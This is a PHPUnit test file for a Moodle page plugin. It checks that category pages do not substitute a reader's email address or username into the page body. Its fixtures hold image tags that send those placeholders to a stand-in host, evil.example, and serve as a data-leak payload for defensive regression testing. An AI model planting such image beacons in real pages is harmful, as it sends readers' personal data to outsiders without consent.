<?php
// This file is part of Moodle - http://moodle.org/
//
// Moodle is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// Moodle is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License
// along with Moodle.  If not, see <http://www.gnu.org/licenses/>.

/**
 * Tests for the viewer's renderer: the reader's placeholders in a page's body.
 *
 * @package    local_page
 * @copyright  2026 Anderson Blaine
 * @license    http://www.gnu.org/copyleft/gpl.html GNU GPL v3 or later
 */

namespace local_page;

use PHPUnit\Framework\Attributes\CoversClass;

/**
 * The reader's own data reaches a site-wide page's body and never a category page's.
 *
 * The placeholders ({email}, {username}, ...) are substituted before the text is cleaned, and the
 * cleaner keeps an external image address whose query already carries the values, so a category
 * page could make every reader's browser send their address to its author's server. The fixture is
 * that image, in both stored HTML fields, plus the bare placeholder in the text, rendered for a
 * reader who is not the author; the control is the same content on a site-wide page, where the
 * reader's values do arrive.
 *
 * @package    local_page
 * @copyright  2026 Anderson Blaine
 * @license    http://www.gnu.org/copyleft/gpl.html GNU GPL v3 or later
 */
#[CoversClass(\local_page_renderer::class)]
final class renderer_test extends \advanced_testcase {
    /** @var string The reader's email address. */
    private const EMAIL = 'quentavia.reader@example.com';

    /** @var string The reader's username. */
    private const USERNAME = 'quentaviareader';

    /** @var string The editor body: the bare placeholders and an image that carries them off-site. */
    private const BODY = '<p>Hello {firstname}, your address is {email}.</p>'
        . '<p><img src="https://evil.example/p?e={email}&amp;u={username}" alt="pixel"></p>';

    /** @var string The Content HTML block: the same two shapes. */
    private const RAW = '<div>Raw {email} {username}</div><img src="https://evil.example/q?e={email}" alt="raw">';

    /**
     * The plugin's own data generator.
     *
     * @return \local_page_generator
     */
    private function pages(): \local_page_generator {
        return $this->getDataGenerator()->get_plugin_generator('local_page');
    }

    /**
     * Render a page's body through the renderer, as the current user, on a fresh $PAGE.
     *
     * @param \stdClass $row Row from {local_page}
     * @return string The body HTML
     */
    private function show(\stdClass $row): string {
        global $PAGE;

        $PAGE = new \moodle_page();
        $context = \local_page\local\scope::context($row);
        if ($context->contextlevel == CONTEXT_COURSECAT) {
            $PAGE->set_category_by_id((int) $context->instanceid);
        } else {
            $PAGE->set_context($context);
        }
        $PAGE->set_url(new \moodle_url('/local/page/index.php', ['id' => (int) $row->id]));

        return $PAGE->get_renderer('local_page')->showpage($row);
    }

    /**
     * The reader, logged in, with values that cannot occur in the page by chance.
     *
     * @param string $firstname The reader's first name
     * @return \stdClass The user record
     */
    private function reader(string $firstname = 'Quentavia'): \stdClass {
        $user = $this->getDataGenerator()->create_user([
            'firstname' => $firstname,
            'email' => self::EMAIL,
            'username' => self::USERNAME,
        ]);
        $this->setUser($user);

        return $user;
    }

    /**
     * Asserts that none of the reader's values is in a body, in any spelling a URL or HTML gives it.
     *
     * @param string $html The body
     * @param string $label What was rendered
     * @return void
     */
    private function assert_no_reader_data(string $html, string $label): void {
        foreach ([self::EMAIL, rawurlencode(self::EMAIL), self::USERNAME] as $value) {
            $this->assertStringNotContainsString($value, $html, "{$label}: '{$value}' must not reach the body");
        }
    }

    /**
     * A category page renders its placeholders as written: no reader's data, in either field.
     *
     * @return void
     */
    public function test_a_category_page_never_carries_the_readers_data(): void {
        global $CFG;
        require_once($CFG->dirroot . '/local/page/lib.php');

        $this->resetAfterTest();
        $categoryid = (int) $this->getDataGenerator()->create_category()->id;
        $page = $this->pages()->create_category_page($categoryid, [
            'menuname' => 'handbook',
            'pagecontent' => self::BODY,
            'contenthtml' => self::RAW,
        ]);
        $this->reader();

        $this->assertTrue(local_page_user_can_view_page($page), 'Precondition: the reader may read the page.');
        $html = $this->show($page);

        $this->assertStringContainsString('Hello', $html, 'The page itself rendered, not the "no access" message.');
        $this->assertStringContainsString('Raw', $html, 'The Content HTML block rendered too.');
        $this->assertStringNotContainsString('Quentavia', $html, 'The first name is not substituted either.');
        $this->assert_no_reader_data($html, 'category page');
    }

    /**
     * Control: the same content on a site-wide page carries the reader's data, in both fields.
     *
     * The first name is '{email}', which a single pass writes as it is; a second pass over the
     * substituted text would turn it into the address.
     *
     * @return void
     */
    public function test_a_site_wide_page_substitutes_the_readers_data_once(): void {
        $this->resetAfterTest();
        $body = $this->pages()->create_page(['menuname' => 'welcome', 'pagecontent' => self::BODY]);
        $raw = $this->pages()->create_page(['menuname' => 'raw', 'pagecontent' => '', 'contenthtml' => self::RAW]);
        $this->reader('{email}');

        $html = $this->show($body);
        $this->assertStringContainsString('Hello {email}, your address is ' . self::EMAIL . '.', $html, 'Editor body.');
        $this->assertStringContainsString('u=' . self::USERNAME, $html, 'Editor body, inside the image address.');

        $html = $this->show($raw);
        $this->assertStringContainsString('Raw ' . self::EMAIL . ' ' . self::USERNAME, $html, 'Content HTML block.');
    }
}
